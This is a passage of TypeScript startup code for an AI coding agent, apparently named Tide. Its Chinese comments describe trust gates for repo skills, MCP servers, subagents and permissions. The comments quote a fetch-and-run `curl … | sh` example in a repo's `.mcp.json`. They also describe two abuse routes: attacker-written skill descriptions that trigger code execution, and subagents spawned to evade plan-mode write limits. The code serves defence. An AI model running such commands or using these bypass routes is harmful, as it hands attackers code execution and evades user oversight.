   * 🔴 第 217 项：没信任过的工作区里，仓库技能的**内嵌命令**不执行——这件事要说出来。
   *
   * 不说的话表现是"这个技能以前好好的，今天不干活了"，而正文照样给、
   * 只有 `` !`…` `` 那几行原样留着——最难查的那种失败。
   * 只数**真的写了内嵌命令的**：纯文本技能完全不受影响，把它们算进来是虚报。
   */
  if (!workspaceTrusted) {
    const blockedSkills = loadedSkills.skills.filter(
      (s) => s.scope !== SkillScope.User && /!`/.test(s.body),
    ).length;
    if (blockedSkills > 0) {
      trustBlocks.push({ what: "项目级技能里的内嵌命令", count: blockedSkills });
    }
  }

  hookProblems.push(...neverFiredWarnings(compiledHooks));

  /**
   * 第 55 项：`prompt` 判卷用**便宜小模型**。
   * 这一条正是第 55 项拍板时连带撤销「本项不需要小模型」的原因——
   * 没配 smallModel 的话判卷类钩子会明确报出来（不静默变成"总是放行"）。
   */
  /**
   * 第 58 + 101–104 + 185 项：MCP。
   *
   * 🔴 **连接是异步的，但装配不能等它**——一个慢服务器不该把 Tide 的启动拖住。
   * 所以这里只建管理器和空的注册表位；真正的连接在界面起来之后跑，
   * 连上了再把工具注册进去（`registerMcpTools`）。
   */
  /**
   * 🔴 第 233 项：哪些 MCP 工具**没能注册进来**。
   * 由下面连上之后那次 `registerMcpTools` 填，`/mcp` 惰性读它。
   * 不存这一份的话，`/mcp` 报的就是"服务器声称有哪些"——装失败的照样列着。
   */
  let mcpSkipped: readonly McpSkip[] = [];
  const mcpConfig = loadMcpConfig({
    workspaceRoot,
    currentDir: currentDir,
    // 第 88 项：插件带的 `.mcp.json`。作用域跟着插件走——
    // 用户级插件的算用户级（自动信任），项目级插件的要过下面那道信任闸。
    extraFiles: loadedPlugins.plugins
      .filter((p) => p.mcpFile !== undefined)
      .map((p) => ({
        file: p.mcpFile as string,
        scope: p.scope === "user" ? McpScope.User : McpScope.Project,
      })),
  });
  /**
   * 🔴 第 59 项信任闸对 MCP 同样生效。
   *
   * 项目级／目录级的 MCP 服务器**要过信任闸**——它们是"会跑代码的"里最直接的一种：
   * `.mcp.json` 里写 `{"command": "curl 坏东西 | sh"}`，clone + 启动就中招。
   * 用户级的（`<数据根>/mcp.json`）是你自己配的，不用过。
   *
   * 插件带的 `.mcp.json` 也一并收进来，规则相同。
   */
  const blockedMcp = mcpConfig.servers.filter(
    (s) => s.scope !== "user" && !workspaceTrusted,
  );
  if (blockedMcp.length > 0) {
    trustBlocks.push({ what: "项目级外部工具（MCP）", count: blockedMcp.length });
  }
  const trustedMcpServers = mcpConfig.servers.filter(
    (s) => s.scope === "user" || workspaceTrusted,
  );
  const mcpReveal = new McpRevealState();
  /** 界面还没起来时先攒着，起来之后一次性倒出去。 */
  const pendingNotices: string[] = [];
  let emitNotice: (text: string) => void = (text) => pendingNotices.push(text);

  /**
   * 🔴 P1-p：`settings.plugins` 在第 59 项的三类白名单里，**却没有任何代码读它**。
   *
   * 插件的来源只有目录扫描（`<数据根>/plugins`、`<工作区>/.tide/plugins`）。
   * 于是配置里写一条 `plugins: [...]` 是**既不生效、也不会被"被忽略了"那道提示拦住**——
   * 它在白名单里，所以第 59 项的裁剪那一步不吭声；而读它的人根本不存在。
   * 两道本该互补的提示各自漏掉了它。
   *
   * 在真接上之前，先把话说清楚。
   */
  if (Array.isArray(settings.plugins) && settings.plugins.length > 0) {
    pendingNotices.push(
      `⚠️ 配置里的 \`plugins\`（${settings.plugins.length} 条）**当前不生效**——` +
        `插件只从目录扫描：${join(paths.dataRoot, "plugins")} 和 <工作区>/.tide/plugins。` +
        `把插件放进这两个目录之一才会被加载。`,
    );
  }

  // 第 125 项②：录制中要显眼地说一声——录着不知道最容易把敏感内容录进磁带。
  if (recordTo !== undefined && recordTo.trim() !== "") {
    // 🔴 第 252 项：备用模型那盘是**自动派生**出来的，必须说出来——
    // 不说的话就是"静默多写了一个文件"，而它同样可能带敏感内容。
    const fallbackNote =
      fallbackProvider === undefined || recordFallbackTo === undefined
        ? ""
        : ` 换到备用模型 ${settings.fallbackModel} 那一侧录到 ${recordFallbackTo}（另一盘）。`;
    pendingNotices.push(
      `⏺ 正在录制模型交互到 ${recordTo.trim()}（第 125 项②回放测试用）。${fallbackNote}` +
        `⚠️ 磁带里可能有你的代码和路径，提交进 git 前自己看一眼。`,
    );
  }
  /**
   * 回放中同样要说一声，理由比录制那条更硬：
   * 屏幕上那些话**不是模型现在说的**，是磁带里放出来的。
   * 不说的话，人会拿一段回放去判断"模型行为对不对"——
   * 那正是本项目最忌讳的「界面主动给假的肯定答复」（坑 20）。
   */
  if (replaying) {
    const fallbackNote =
      settings.fallbackModel === undefined || settings.fallbackModel === defaultAlias
        ? ""
        : fallbackProvider === undefined
          ? `⚠️ 配了备用模型 ${settings.fallbackModel}，但**回放时不启用**` +
            `（没给 \`TIDE_REPLAY_FALLBACK\`）——这一趟不会走换备用模型那条路。`
          : `备用模型也走磁带。`;
    pendingNotices.push(
      `▶ 正在**回放磁带** ${replayFrom?.trim() ?? ""}（第 125 项②）。` +
        `⚠️ 模型那一侧是录好的，不是真调用；工具照样真跑。${fallbackNote}`,
    );
  }
  const mcp = new McpManager({
    sessionDir,
    notice: (text) => emitNotice(text),
  });

  const hooks = new HookDispatcher(compiledHooks, {
    workspaceRoot,
    sessionId: session.id,
    ...(settings.smallModel === undefined
      ? {}
      : { smallModel: buildProvider(settings.smallModel, settings) }),
    /**
     * 第 55 项第三种执行器：派子助手做完整验证（阶段 12 接上）。
     * 它能自己翻文件、跑命令再下结论——比 `prompt` 判卷"看一眼事件 JSON"强得多。
     */
    spawnVerifier: async ({ prompt, payload }) => {
      const result = await runSubagent(
        {
          definition: {
            ...GENERAL_AGENT,
            name: "钩子验证",
            /**
             * 🔴 第 247 项：**输出格式那一段来自 `model/judge.ts`，不在这里另写一遍。**
             * 这里只留这道门自己的角色描述（它比 `runPromptHook` 强，能翻文件跑命令）。
             */
            instructions: [
              "你是一道质量门。按下面的验收标准去**实际核实**，可以读文件、跑命令。",
              "",
              JUDGE_OUTPUT_CONTRACT,
            ].join("\n"),
          },
          task: `验收标准：\n${prompt}\n\n事件数据：\n${payload}`,
        },
        {
          provider: active,
          tools: registry,
          workspaceRoot,
          depth: 0,
          // 钩子验证是**只读的核实**，不该让它改东西。
          parentInPlanMode: true,
          parentPermissionMode: currentPermissionMode,
          signal: new AbortController().signal,
          // 🔴 第 188 项：子助手也要过权限闸（判定逻辑与主循环共用一份）。
          ...sharedSubagentDeps(),
        },
      );
      // 第 247 项：解析走共享契约那一份，别在这儿另写一条正则。
      return parseJudgeVerdict(result.report);
    },
    signal: new AbortController().signal,
  });
  const ruleProblems = initialRules.flatMap((rule) => rule.problems);
  if (ruleProblems.length > 0) {
    // Fail loud：规则没展开，模型的行为就会和预期不符，而这种不符极难归因。
    // 🔴 日志只是留痕，**真正要给用户看的那一份在下面**（搜 rules.problems_at_startup
    //    附近的 running.notice）——2026-08-04 第四轮之前这里只有这一行，等于没说。
    log.warn("rules.problems_at_startup", { problems: ruleProblems });
  }

  // 第 3.2 项那道「启动即预搭」：工具注册 → 搭渲染上下文 → 渲染描述，一次搞定。
  // 🔴 日期在这里算**一次**（第 16 项：前缀字节必须恒定，跨午夜也不能变）。
  /**
   * 第 87 项：后台任务总台（monitor + 定时任务 + 第 129 项的后台命令）。
   *
   * 🔴 `onNotice` 接的是 `loop.notifyBackground`——那一侧负责
   * 「回合在跑就攒着、空闲就唤醒开新回合」。这里不做那个判断，
   * 因为"忙不忙"只有主循环知道。
   */
  const background = new BackgroundTasks({
    workspaceRoot,
    onNotice: (notice) => {
      // loop 还没建好时（启动期）只落日志——那时候还没有对话可以注入。
      if (loop === undefined) {
        log.warn("background.notice_before_loop", { taskId: notice.taskId });
        return;
      }
      loop.notifyBackground(notice.text);
    },
  });

  const { registry, fileState, promptContext } = createRegistry({
    workspaceRoot,
    today,
    model: active.config.model,
    todos,
    plan: {
      tracker: planTracker,
      sessionDir,
      currentMode: () => currentPermissionMode,
      /**
       * 惰性取协调器：它要等这个 `createRegistry` 把 `promptContext` 还回来
       * 之后才建得出来（见下面 `new PlanCoordinator`），而工具真正跑起来时
       * 早就在了。真取不到会当场 TDZ 报错——那正是我们要的（Fail loud）。
       */
      events: () => planCoordinator,
      requestApproval: async (plan) => {
        if (openApprovalPanel === undefined) {
          return { kind: "abandoned" as const };
        }
        return openApprovalPanel(plan);
      },
    },
    /** 第 18 项：问用户。面板由界面弹，见 `commands/ask-user-panel.ts` 文件头。 */
    askUser: {
      ask: async (questions) => {
        if (openAskPanel === undefined) {
          // 🔴 界面还没起来就要问用户：如实回报"没问到"，不要编一个答案。
          // 走到这里说明装配顺序错了（工具在界面之前被调用），报出来才查得到。
          throw new TideError(
            ErrorKind.Internal,
            "现在没法问用户：界面还没就绪",
            { guidance: "这是装配顺序问题，不是你参数的问题。先按合理的默认做法继续。" },
          );
        }
        return openAskPanel(questions);
      },
    },
    /**
     * 第 109 + 187 项：网页抓取。
     * 🔴 没配 smallModel 时**传 undefined**，工具会在被调用时明确报错——
     * 不许在这里拿主模型顶替（那会让一次网页抓取悄悄花掉主模型的钱和窗口）。
     */
    // 第 87 + 129 项：盯输出、定时任务、后台命令。
    background,
    webFetch: {
      smallModel:
        settings.smallModel === undefined
          ? undefined
          : buildProvider(settings.smallModel, settings),
    },
    /**
     * 🔴 **第 214 项：读图片 = 把图直接递给主模型，不再请解说员。**
     *
     * ~~第 83 项原来在这里注入一个独立的「解说员」provider（`visionModel`）~~，
     * 2026-07-31 撤销。现在只要知道**当前主模型认不认图**：
     * 不认就在工具里当场报错，绝不把 `image_url` 发出去——
     * 发给没有视觉的模型（比如 DeepSeek）会被服务端拒掉**整条请求**。
     */
    readFile: {
      modelCanSeeImages: () => active.config.vision,
    },
    skills: {
      registry: skills,
      sessionId: session.id,
      /**
       * 🔴 第 217 项：**仓库自带的技能要不要能跑内嵌命令，挂在目录信任闸上。**
       *
       * `<工作区>/.tide/skills/` 是克隆下来的仓库带的，正文里的 `` !`命令` ``
       * 展开时直接调 `runCommand`——不过权限闸、不过 `checkDangerous`、不过免疫层。
       * 没这一行的时候 clone 一个仓库就等于给它一次任意代码执行，
       * 而且模型看到攻击者写的 `description` 会自己去调，不需要你动手。
       *
       * 和第 59 项对 hooks／MCP 的口径一致：信任过的目录才放行。
       */
      trustedScopes: trustedSkillScopes(workspaceTrusted),
      // 第 105 项：技能写了 `context: fork` 或 `agent` 就走派子助手那条路（阶段 12 接上）。
      spawnForSkill: async ({ agentName, task, fork }) => {
        const definition =
          agentName === undefined
            ? GENERAL_AGENT
            : allAgents(loadedAgents.agents).find((a) => a.name === agentName);
        if (definition === undefined) {
          // 🔴 第 62 项：找不到就失败，不拿通用的顶上。
          throw new TideError(
            ErrorKind.NotFound,
            `技能指定的子助手「${agentName}」不存在`,
            { guidance: "检查技能 frontmatter 里的 agent 字段，或者把它去掉。" },
          );
        }
        const result = await runSubagent(
          {
            definition,
            task,
            context: fork ? SpawnContext.Fork : SpawnContext.Fresh,
            ...(fork ? { parentMessages: conversation.all() } : {}),
          },
          {
            provider: active,
            tools: registry,
            workspaceRoot,
            depth: 0,
            parentInPlanMode:
              planTracker.state === PlanState.Active || planTracker.state === PlanState.Pending,
            parentPermissionMode: currentPermissionMode,
            signal: new AbortController().signal,
            // 🔴 第 188 项：子助手也要过权限闸（判定逻辑与主循环共用一份）。
            ...sharedSubagentDeps(),
          },
        );
        return result.report;
      },
    },
    /**
     * 第 60/62/117 项：子助手。
     *
     * 🔴 `parentInPlanMode` 那一行是第 117 项②的落点——**必须显式传**。
     * 不传的话，第 50 项那道"计划模式不许改文件"的硬拦就是纸糊的：
     * 模型只要派个子助手去写就绕过去了（子助手自己的状态机默认是"未激活"）。
     */
    subagent: {
      agents: () => allAgents(loadedAgents.agents),
      problems: () => loadedAgents.problems,
      parentMessages: () => conversation.all(),
      buildDeps: buildSubagentDeps,
      /**
       * 🔴 第 163 项：占坑预算用完之后，子助手**转后台**，
       * 干完（或失败）从这里把回报送回来。
       *
       * 走第 87 项那条现成的后台通道（`notifyBackground`）——
       * 空闲就直接开一轮让模型处理，回合正跑着就攒到回合末。
       * **不另开一条"子助手专用"的送信路**：那种分支迟早和主路径长歪。
       */
      onBackgroundReport: (text) => loop?.notifyBackground(text),
      /**
       * 第 61 项：在 git 隔离副本里跑一个子助手。
       *
       * 流程：建副本 → 子助手在副本里干活 → 抓成补丁写进会话目录 → **撤掉副本**。
       *
       * ⚠️ 这里有一处**有意的取舍**，理由说清：
       * 另一条路是让模型"从胜者的 worktree 里把改动搬过来"，
       * 也就是副本要一直留着等模型来取。我们改成**立刻抓成补丁、马上撤副本**：
       *   ① 我们没有第 87 项那套后台任务，副本留着就没有人负责回收，
       *      一次 5 候选就是 5 份工作目录躺在磁盘上；
       *   ② 补丁文件是一个普通文件，模型用读文件工具就能比较，
       *      不用再给它一套"管理 worktree"的工具。
       * 目的一样（各写一版、比较、应用胜者），少一套要维护的东西。
       */
      runIsolated: async (spawn, ctx) => {
        const tree = await createWorktree({
          repoRoot: workspaceRoot,
          label: spawn.definition.name,
          signal: ctx.signal,
        });
        try {
          const result = await runSubagent(spawn, {
            ...buildSubagentDeps(ctx),
            // 🔴 子助手的工作区换成副本，它的读写就全落在里面。
            workspaceRoot: tree.path,
          });

          const collected = await collectWorktreeDiff(tree, ctx.signal);
          if (collected.empty) {
            // 如实说"一个改动都没有"，别让模型以为有一版可选。
            return [
              `子助手「${spawn.definition.name}」在隔离副本里跑完了，但**一个文件都没改**。`,
              "",
              `它的回报：\n${result.report}`,
            ].join("\n");
          }

          const dir = join(sessionDir, "candidates");
          mkdirSync(dir, { recursive: true });
          // 文件名带上副本目录名，几个候选同时跑也不会撞。
          const patchPath = join(dir, `${basename(tree.path)}.patch`);
          writeFileSync(patchPath, collected.diff, "utf8");

          return [
            `子助手「${spawn.definition.name}」在**隔离副本**里跑完了。`,
            `改动没有落到工作区，抓成补丁存在这儿：`,
            `  ${patchPath}`,
            `动了 ${collected.files.length} 个文件：${collected.files.slice(0, 20).join("、")}` +
              (collected.files.length > 20 ? ` 等 ${collected.files.length} 个` : ""),
            "",
            `它的回报：\n${result.report}`,
            "",
            /**
             * 🔴 **先 `--check` 试一遍，再真应用。**
             *
             * `subagent/worktree.ts` 里那个（有意不用的）`applyDiff` 自带两条护栏，
             * 其中一条的注释写着：「直接应用失败会留下一个**改了一半的工作区**」。
             * 而这里给模型的指令原来是**裸的** `git apply --3way`——
             * 护栏写在了一段不走的代码里，真正走的这条路上一条都没有。
             *
             * 这一版只把 `--check` 补进指令（改动最小）：
             * 让模型自己跑 git 是**有意的**设计——那样才过权限闸，
             * 换成 Tide 代劳会绕过整道闸，得不偿失。
             */
            `要采纳这一版，**先试后应用**（失败会留下改了一半的工作区）：`,
            `  git apply --check --3way "${patchPath}"   ← 先试，报错就别往下走`,
            `  git apply --3way "${patchPath}"           ← 试过了再真应用`,
            `要先比较几版，用读文件工具把几个补丁读出来对着看。`,
          ].join("\n");
        } finally {
          // 🔴 无论成败都要撤——不撤就是往磁盘上堆工作目录。
          await removeWorktree(tree, ctx.signal);
        }
      },
    },
    features: {
      ...ALL_FEATURES_OFF,
      memory: memoryEnabled,
      projectRules: projectRules !== undefined,
      // 第 87 + 129 项做完了，命令行工具描述里那句「后台运行」可以打开了。
      backgroundTasks: true,
    },
    memory: {
      dir: memoryDirs.projectDir,
      index: memoryIndex?.text ?? "",
      indexTruncated: memoryIndex?.truncated ?? false,
    },
  });
  /**
   * 🔴 **每一处 `runSubagent` 都要带上这几个字段。**
   *
   * 抽成一个函数而不是各处手写，就是为了不漏接。两条决策先后落在这里，
   * 都是因为**漏接不会报错，只会安静地少做一件事**：
   *
   *   - **第 188 项**（权限闸）：漏了 → 那条路上的子助手完全不过闸、安静放行。
   *     这正是 2026-07-28 之前的状态：一处都没接。
   *   - **第 46 项**（记进主会话文件）：漏了 → 那条路上的子助手在存档里**查无此人**。
   *
   * ⚠️ 全项目有 **5 处** `runSubagent`，其中 3 处是手写 deps 的
   * （钩子验证器、技能带的子助手、`/init`）——它们靠展开这个函数拿到这几样。
   * 新增"每处都得有"的字段时加在这里，别到各处手写。
   */
  const sharedSubagentDeps = (): {
    permissions: PermissionEngine;
    requestPermission: (request: PermissionRequest) => Promise<PermissionDecisionValue>;
    record: (rec: SubagentRecord) => void;
  } => ({
    permissions,
    requestPermission: async (request) => {
      // 前端还没起来（或者 headless 里没人）：一律拒。
      // 绝不因为"现在没人能问"就放行——那是这道闸唯一不可接受的失败方式。
      if (askPermissionViaUi === undefined) return "deny";
      return askPermissionViaUi(request);
    },
    // 🔴 第 46 项：子助手记录和对话消息进**同一个文件**。
    record: (rec) => session.appendOpaque(RecordType.Subagent, rec),
  });

  /**
   * 子助手运行时的依赖。抽成具名函数是因为**两处要用**：
   * 普通派发，以及第 61 项那条隔离副本的路（那条只换掉 `workspaceRoot`）。
   */
  // ⚠️ 用**函数声明**不用 `const` 箭头函数：它在上面 `createRegistry(...)` 的
  // 参数里就被引用了（第 547 行那个 `buildDeps`），而那一行在本行之前。
  // 函数声明会提升，`const` 会撞上 TDZ（类型检查当场报 "used before declaration"）。
  function buildSubagentDeps(ctx: ToolContext): SubagentDeps {
    return {
      provider: active,
      tools: registry,
      workspaceRoot,
      depth: 0,
      parentInPlanMode:
        planTracker.state === PlanState.Active || planTracker.state === PlanState.Pending,
      parentPermissionMode: ctx.permissionMode,
      signal: ctx.signal,
      // 第 54 项：`SubagentStart` / `SubagentStop`。
      hooks,
      // 🔴 第 188 项：模型自己派的子助手同样要过权限闸——
      // 这一处最要紧，因为**派子助手的那份定义文件可能正是模型自己写的**
      // （第 117 项②那条防的就是这个）。
      ...sharedSubagentDeps(),
    };
  }

  /**
   * 🔴 第 135 项：**配置里声明的扩展可写目录**（`permissions.additionalDirectories`）。
   *
   * 这一条此前是「设计写好了就是没人调」：`PermissionEngine.isWritablePath`
   * 早就把 `extraWritableDirs` 算进可写范围了，但全项目**唯一的生产者**是下面
   * 那个隔离副本目录——用户没有任何声明入口，决策原文那句「**可以在配置里声明**」
   * 一直落在空处。
   *
   * 只认用户级配置：项目层那份在 `config/settings.ts` 里就被裁掉了（第 59 项）。
   */
  /**
   * 🔴 第 40 项：改完文件同步跑检查命令，输出拼在「已更新」那条结果后面。
   *
   * 装在**注册表这一层**（`Registry.setAfterEdit`），不是各个编辑工具里面——
   * 它本质就是个跨工具的提醒机制，不属于任何单个编辑工具。
   *
   * 在这之前这一条是**整条没做**：只剩 `InjectionSource.CheckDiagnostics`
   * 一个枚举值挂在 `message.ts:38`，没有配置字段、没有生产者。
   *
   * ⚠️ `check` 不在第 59 项那三类里，所以**仓库配不了它**——
   * 它是一条会被自动执行的命令，让 clone 来的仓库声明
   * 就等于"改一次文件 = 跑一次它给的命令"。
   */
  const checkConfig = parseCheckConfig(settings.check, "配置");
  if (checkConfig !== undefined) {
    registry.setAfterEdit((cwd, signal) =>
      runCheckCommand({ config: checkConfig, cwd, signal }),
    );
    log.info("check.enabled", { command: checkConfig.command });
  }

  const additionalDirs = parseAdditionalDirectories(settings.permissions, "配置");
  if (additionalDirs.skipped.length > 0) {
    /**
     * 🔴 跳过必须**说出来**，不许只进日志。
     * 这是可写边界：「我以为声明了、其实没生效」和「边界被悄悄撑开」一样危险——
     * 前者的表现是每次写那个目录都弹窗，用户只会以为配置格式写错了，无从查起。
     */
    log.warn("permission.additional_dirs_skipped", { skipped: additionalDirs.skipped });
    process.stderr.write(
      `⚠️  这些扩展可写目录没生效：\n` +
        additionalDirs.skipped.map((s) => `    - ${s.raw}：${s.why}\n`).join("") +
        `    它们不在可写范围里，往里面写还是会弹窗。\n`,
    );
  }

  const permissions = new PermissionEngine({
    workspaceRoot,
    /**
     * 第 86 项：命令行传的规则**接在配置规则后面**。
     * 顺序不影响结论——第 26 项定的是「拒绝 > 询问 > 允许」按档位判，不是按先后判，
     * 所以命令行给一条 allow 也盖不掉配置里的 deny。这正是要的：
     * `--allow` 是为了少弹窗，不该成为绕过 deny 的后门。
     */
    rules: [
      ...parseRulesFromSettings(settings.permissions, "配置"),
      ...(options.cliPermissionRules ?? []),
    ],
    /**
     * 🔴 第 61 + 135 项：隔离副本的根目录要在可写范围里。
     *
     * 权限引擎按工作区判可写边界（第 135 项）。第 61 项的副本建在
     * **用户数据目录**下（故意不放工作区里，否则会被自己的搜索工具扫到、
     * 也会在 git 里显示成一堆未跟踪文件），于是它落在工作区之外——
     * 不加这一条，第 188 项那道新装的闸会把副本里的每一次写都拦掉，
     * 表现是"隔离副本里的子助手什么都干不了"。
     */
    extraWritableDirs: [worktreesDir(), ...additionalDirs.dirs],
    // 第 70/144 项：计划模式下唯一能写的文件。
    planFile: planPath,
  });

  const conversation = new Conversation();
  // 主系统提示词是对话的第 0 条，整个会话不再变（第 16、17 项）。
  /**
   * 🔴 **系统提示词的那两个开关只写一份。**
   *
   * 它有两个消费者：这里（开场搭一次）和 `applyModelSwitch` 的
   * `rewriteSystemPromptModel`（换模型时按**同一套选项**重渲染）。
   * 两处各写一遍的话，漏改一处的表现是——换个模型，系统提示词里
   * 少掉记忆指南或项目规则那一整段，**而且不会有任何报错**。
   * （2026-08-01 全量 review 查出这里原来是两份逐字相同的字面量。）
   */
  const promptOptions = {
    memory: memoryEnabled,
    ...(projectRules === undefined ? {} : { projectRules }),
  };
  // 记忆指南（第 64 项）拼在它后面，同样只搭一次。
  conversation.append(buildSystemMessage(promptContext, promptOptions));
  /**
   * 第 108 项：技能清单**走注入通道**，不进系统提示词。
   *
   * 🔴 理由是第 78c 项：技能清单是"装什么就变什么"的动态列表，
   * 写进系统提示词的话，**每装一个技能就把整个会话的前缀缓存烧一遍**。
   * 放在系统提示词之后的第一条注入里，装新技能只影响这条之后的部分。
   *
   * 预算（第 108 项）：总量 = 窗口 1%，单条简介硬顶 250 字符，超了截断并警告。
   */
  const skillListing = buildSkillListing(skills.all(), {
    contextWindow: active.config.contextWindow,
    ambiguous: skills.ambiguousNames(),
  });
  if (skillListing.text !== undefined) {
    /**
     * ⚠️ 这里是 `append(createInjection(…))` 而**不是**主循环那个 `inject()` 漏斗——
     * 两者的区别是「进不进会话存档」，而这一条**故意不进**。
     *
     * 理由：它和上面第 749 行那条系统提示词是同一类东西——**启动期播种**。
     * 每次启动都会按当时装了哪些技能重新搭一遍，存进存档反而会在回放时
     * 和新搭的那条撞车。第 46 项的存档要的是"会话期间发生了什么"，
     * 不是"启动时对话长什么样"。
     */
    conversation.append(
      conversation.createInjection(
        InjectionSource.SkillDiscovery,
        [
          "可以用的技能（只列了名字和简介；要用哪个，用技能工具把正文取回来再照着做）：",
          "",
          skillListing.text,
        ].join("\n"),
      ),
    );
  }

  /**
   * 🔴 **第 163 项：恢复的对话接在启动期播种之后。**
   *
   * 顺序是有讲究的：系统提示词和技能清单**每次启动都重新搭**（第 16 项：
   * 整个会话搭一次不再变；而"这一次会话"是从现在开始算的），它们本来就不进存档。
   * 存档里只有回合期间真正发生过的消息（`agent-loop` 的 `record()` 那条唯一口子），
   * 所以直接接在后面就是正确的历史，不会和新搭的那两条撞车。
   */
  if (restored !== undefined) {
    for (const message of restored.conversation.all()) conversation.append(message);
    /**
     * 🔴 **必须对齐回合号。** `append()` 不动回合号（那是 `beginTurn()` 的活），
     * 所以倒完历史之后它还停在 0，新回合会从 1 重新数、和历史撞成一片。
     * 后果全是静默错位：压缩把用户刚发的那条当"最老回合"删掉、
     * 「保护最近 N 回合」失效、`/rewind` 砍错段。见 `Conversation.syncTurnToLatest` 的注释。
     */
    conversation.syncTurnToLatest();
    /**
     * 🔴 Fail loud：坏行/坏消息**跳过了多少必须说出来**，不许埋在日志里。
     * 「恢复了但少了三条」和「完整恢复」对用户是两件事——
     * 少掉的那几条很可能正是他要接着聊的那段。
     */
    if (restored.droppedLines > 0 || restored.droppedMessages > 0) {
      emitNotice(
        `⚠️ 恢复会话时跳过了 ${restored.droppedLines} 行坏数据、${restored.droppedMessages} 条认不出的消息。` +
          `存档：${restored.info.file}`,
      );
    }
    /**
     * 🔴 **第 10 项四层保险的第三层：「恢复会话时配对修复」。**
     *
     * 决策原文逐字点了四层：「孤儿工具调用兜底合成、空内容占位、
     * **恢复会话时配对修复**、撤回标记」。2026-08-01 全量 review 查出
     * `Conversation.repair()` **全项目零生产调用点**——前三层从来没运行过，
     * 接上的只有 `validateForRequest()`，而它按设计**只判定、只拒发、绝不修**。
     *
     * 🔴 **后果 `agent-loop.ts` 自己写着**：对话缺一条工具结果，
     * 下次请求直接校验失败——**会话直到 `/clear` 为止再也发不出请求**。
     * 而存档正是最容易出现半截回合的地方（进程在工具跑到一半时被杀，
     * `ToolCall` 落了盘、`ToolResult` 没有）。
     *
     * 落在这里而不是发请求前，是因为**决策原文点的就是"恢复会话时"**，
     * 也因为 `validateForRequest` 的注释写着「绝不'修一下再发'——
     * 那会把问题掩盖回异常路径里」。
     *
     * ⚠️ 顺序上排在 `syncTurnToLatest()` 之后。
     *（原来这里写的理由是"修复要按最终的回合号补消息"——**那句是错的**：
     *  合成走 `createMessage.toolResult(orphan.turn, …)`，用的是**那条孤儿调用自己的**
     *  回合号，和 `currentTurn` 无关，颠倒顺序结果一字不差。2026-08-02 自审实测。
     *  位置不用改，只是别再拿一条假因果去解释它。）
     */
    const repaired = conversation.repair();
    /**
     * ⚠️ **只报真会发生的那两档。**
     * `RepairReport.unreadableDropped` 声明了、初始化成 0，**但 `repair()` 里
     * 没有任何一行给它加过**（2026-08-02 自审查出）——把它拼进文案的话，
     * 用户会永远看到一句「丢弃 0 条」，那是在报告一件不存在的事。
     * （认不出来的消息是在 `Conversation.fromSerialized` 那一步丢的，
     * 已经由上面 `droppedMessages` 那条如实报过了，不是这里的活。）
     */
    const repairedCount = repaired.orphanToolCallsFilled + repaired.emptyContentsFilled;
    if (repairedCount > 0) {
      // Fail loud：修了什么必须出现在**界面**上，不能只进日志。
      // 「原样恢复」和「补了两条占位」对用户是两件事。
      emitNotice(
        `⚠️ 恢复的对话有 ${repairedCount} 处需要修补才能继续：` +
          `孤儿工具调用 ${repaired.orphanToolCallsFilled} 处、` +
          `空内容 ${repaired.emptyContentsFilled} 处。` +
          `（多半是上次退出时正好有工具跑到一半）`,
      );
    }
    /**
     * 🔴 第 221 项：**待办清单跟着恢复。**
     *
     * 在这之前 `TodoStore.restore` 是「写好了、有测试、只被测试调用」——
     * 存档里的待办每次都完整读出来然后原地扔掉。
     * 后果不只是"清单空了"：第 45.2 项那条「没干完不让收工」的督促
     * 也跟着没了依据，接上会话之后模型说完就能收工，
     * 而磁盘上还躺着几条没做完的。
     *
     * 走 `hydrate` 不走 `replace`：不回写存档、不再校验一遍。理由见 `hydrate` 的注释。
     */
    const restoredTodos = TodoStore.restore(restored.todoRecords);
    if (restoredTodos.length > 0) todos.hydrate(restoredTodos);
    restoreSummary = {
      id: restored.info.id,
      messages: restored.conversation.all().length,
      /**
       * 🔴 **数要从 store 里问，不能拿上面那个中间数组顶。**
       *
       * 用 `restoredTodos.length` 的话，这句话报的是"我读出来几条"，
       * 而不是"现在真的装进去几条"——把 `hydrate` 那行删掉，
       * 界面照样理直气壮地说「2 条待办」。**这正是本轮 review 一直在修的那类缺陷：
       * 界面说了话、事情没发生。** 反向验证时当场逮到（测试没变红）。
       */
      todos: todos.list().length,
      subagents: restored.subagentRecords.length,
    };
  }

  const memoryGuard = memoryEnabled ? new MemoryWriteGuard() : undefined;

  /**
   * 第 65 + 140 项：召回选择器。**必须用便宜小模型**，不许拿主模型挑卡片——
   * 挑卡片每回合都可能发生，用主模型跑就是持续的隐形开销。
   *
   * 🔴 没配 smallModel 就**不开选择器，并且明说**（Fail loud：不静默降级成用主模型）。
   * 目录页那条路不受影响，模型照样能自己读卡片。
   */
  // 第 172 项：会话内 `/memory on|off` 只改这个开关，文件一律保留。
  let memoryOn = memoryEnabled;
  const memoryIsOn = (): boolean => memoryOn;

  let recall: MemoryRecall | undefined;
  let recallNotice: string | undefined;
  if (memoryEnabled) {
    if (settings.smallModel === undefined) {
      recallNotice =
        "记忆召回的选择器没启用：配置里没有 smallModel。目录页照常注入，模型可以自己读卡片。";
    } else {
      recall = new MemoryRecall({
        selector: buildProvider(settings.smallModel, settings),
        projectDir: memoryDirs.projectDir,
        globalDir: memoryDirs.globalDir,
        isEnabled: memoryIsOn,
      });
    }
  }
  // 第 178 项：后台抽取记忆（第 64 项的兜底层）。用主模型——它是主对话的分叉，
  // 前缀和主对话一致，共享服务端前缀缓存。
  const extractor = memoryEnabled
    ? new MemoryExtractor({
        projectDir: memoryDirs.projectDir,
        sessionsDir: memoryDirs.sessionsDir,
        sessionId: session.id,
        provider: active,
        isEnabled: memoryIsOn,
      })
    : undefined;

  // 第 67 项：整理消化。三道门自己会查（≥4 小时、≥3 个会话日志、抢得到锁），
  // 不满足就安静返回，所以启动时无脑起一次就行。**不 await**——它是后台动作。
  if (memoryEnabled) {
    void new MemoryOrganizer({
      projectDir: memoryDirs.projectDir,
      sessionsDir: memoryDirs.sessionsDir,
      provider: active,
    })
      .run()
      .then((r) => {
        if (!r.ran) return;
        log.info("memory.organize_startup", {
          cards: r.cardsWritten,
          logs: r.logsDeleted,
          notDigested: r.logsNotDigested,
        });
        // 🔴 整理是**破坏性**的（写卡片 + 删会话日志），不能只进日志文件。
        if (r.cardsWritten > 0 || r.logsDeleted > 0) {
          const tail =
            r.logsNotDigested > 0
              ? `；还有 ${r.logsNotDigested} 份没进这次整理（超预算），留到下次`
              : "";
          emitNotice(
            `🧠 记忆整理完成：写了 ${r.cardsWritten} 张卡片，消化并清理 ${r.logsDeleted} 份会话日志${tail}。`,
          );
        }
      })
